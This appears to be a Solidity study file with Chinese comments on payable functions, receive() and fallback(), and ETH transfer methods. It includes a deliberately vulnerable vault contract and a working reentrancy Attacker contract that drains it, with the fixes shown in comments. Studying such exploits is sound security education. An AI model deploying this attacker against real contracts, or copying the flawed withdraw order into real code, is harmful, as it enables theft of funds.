
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
//--->payable修饰符 关键字 用于标记一个函数或地址接口以太币ETH
    // **没有payable的函数无法接受ETH
    //**写法 
    // address payable public receiver
    //function deposit() public payable{ msg.value 表示接收到的ETH金额 （单位：wei）}
    //**入口
    //



//---> 收款函数：receive() 和 fallback()
//>>>>>>>>>>>>>receive()函数 ，专门用于收钱<<<<<<<<<<<<<<<<
    //使用场景：钱包转账、合约转账、call 等
    //推荐：和 fallback() 一起写，更安全
    // 定义 receive 1.函数必须 external + payable ；2.只能一个 3.没有data时触发
    //@@ receive() external payable { }
    //什么情况触发该函数
        //使用send()/transfer()向合约地址打ETH
        //用户使用钱包向合约转ETH
        //使用call{value：x}("")向合约发ETH
    //接受ETH的合约 示例
    // contract SimpleWallet{
    //     event Received(address sender, uint amount);
    //     receive() external payable{
    //         emit Received(msg.sender,msg.value);
    //     }
    //     function getBalance() public view returns(uint){
    //         return address(this).balance;
    //     }
    // }
//>>>>>>>>>>>@@ fallback函数  万能兜底处理器 捕获所有未知调用<<<<<<<<<<<<
    // 1.可用于接受ETH ；2.经常用作合约的错误兜底函数或代理合约
    //定义
    // fallback() external [payable] { //当函数名不存在、或者 receive 不存在，就执行这里}
    //什么情况触发该函数
        //调用一个合约不存在的函数
        //向合约地址发送ETH +附带data
        //合约没有写receive()，使用send()/transfer()
    //示例
    // contract FallbackDemo{
    //     event FallbackCalled(address sender,uint value,bytes data);
    //     fallback() external payable{
    //         emit FallbackCalled(msg.sender,msg.value,msg.data);
    //     }
    // }
    
    //注意事项
    //fallback()和receive() 可以同时存在，但不能重复定义
    //如果 calldata 是空的，优先执行 receive()，否则执行 fallback()


//--->以太币转账 
        //方式1：address.transfer 固定2300gas 失败自动revert
        //方式2：address.send 2300gas 需要手动检查返回值 
        //方式3：address.call 可调 gas，兼容新版本，官方推荐方式
    // 重入攻击

    //例
contract TransferDemo{
    address payable public receiver;
    constructor(address payable _receiver){
        receiver = _receiver;
    }

    function byTransfer() public payable {
        receiver.transfer(msg.value);
    }

    function bySend() public payable{
        bool success=receiver.send(msg.value);
        require(success,"send failed");
    }
    function byCall() public payable{
        (bool success,) = receiver.call{value: msg.value}("");
        require(success,"call failed");
    }

}

// 易受攻击的合约
// VulnerableVault.sol
contract VulnerableVault {
    mapping(address => uint) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }


    //重入攻击
    function withdraw() external {
        require(balances[msg.sender] > 0, "No balance");

        // 发送 ETH（外部调用，容易被攻击者重入）
        (bool success, ) = msg.sender.call{value: balances[msg.sender]}("");
        require(success, "Transfer failed");

        // 更新余额（放在调用后，导致漏洞）
        balances[msg.sender] = 0;
    }

// 防重入攻击方案一
    // function withdraw() external {
    // uint amount = balances[msg.sender];
    // require(amount > 0, "No balance");
    // // 先更新状态
    // balances[msg.sender] = 0;
    // // 再转账（外部调用）
    // (bool success, ) = msg.sender.call{value: amount}("");
    // require(success, "Transfer failed");
    //   }
    // 方案二 使用 ReentrancyGuard
    //  function withdraw() external nonReentrant {
    //     uint amount = balances[msg.sender];
    //     require(amount > 0, "No balance");
    //     balances[msg.sender] = 0;
    //     (bool success, ) = msg.sender.call{value: amount}("");
    //     require(success, "Transfer failed");
    // }
}

//攻击者合约
contract Attacker {
    VulnerableVault public target;

    constructor(address _target) {
        target = VulnerableVault(_target);
    }

    // 回调函数，趁机再次提取
    receive() external payable {
        if (address(target).balance > 1 ether) {
            target.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need 1 ETH");
        target.deposit{value: 1 ether}();
        target.withdraw();
    }
}